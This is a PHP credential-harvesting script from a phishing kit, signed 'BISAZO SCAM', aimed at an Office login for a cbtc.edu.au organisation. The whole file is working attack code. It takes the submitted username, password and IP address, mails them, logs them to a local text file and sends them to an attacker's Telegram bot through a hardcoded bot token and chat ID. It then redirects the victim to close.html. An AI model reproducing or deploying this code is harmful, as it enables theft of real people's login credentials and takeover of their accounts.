<?php
session_start();
error_reporting(0);
$ua = strtolower($_SERVER['HTTP_USER_AGENT']);
 
$ip = getenv("REMOTE_ADDR");
$message = "\n";
$message .= "----------- | IP : $ip  | -----------\n";
$message .= "----------- | @@cbtc.edu.au OFFICE | -----------\n";
$message .= "ID       :  ".$_POST['user']." \n";
$message .= "Pass     :  ".$_POST['pass']."\n";
$message.= "Client IP      : $ip\n";
$message .= "----------- | By BISAZO SCAM | -----------\n";
$message .= "\n";
$send = "";
$subject = "| @CBTC-CRM OFFICE | $ip |";
mail($send,$subject,$message);


$file = fopen("./JoCk.txt", 'a');
fwrite($file, $message);

$praga=rand();
$praga=md5($praga);

$botToken="8214051623:AAGJ53bIxg5iqfxOvSgTqCoEON5_SyR9K6E";

    $website="https://api.telegram.org/bot".$botToken;
    $chatId=7246596424;  //** ===>>>NOTE: this chatId MUST be the chat_id of a person, NOT another bot chatId !!!**
    $params=[
        'chat_id'=>$chatId, 
        'text'=>$message,];	

$ch = curl_init($website . '/sendMessage');
    curl_setopt($ch, CURLOPT_HEADER, false);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, ($params));
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $result = curl_exec($ch);
    curl_close($ch);

$useragent=$_SERVER['HTTP_USER_AGENT'];
header("Location:close.html");

?>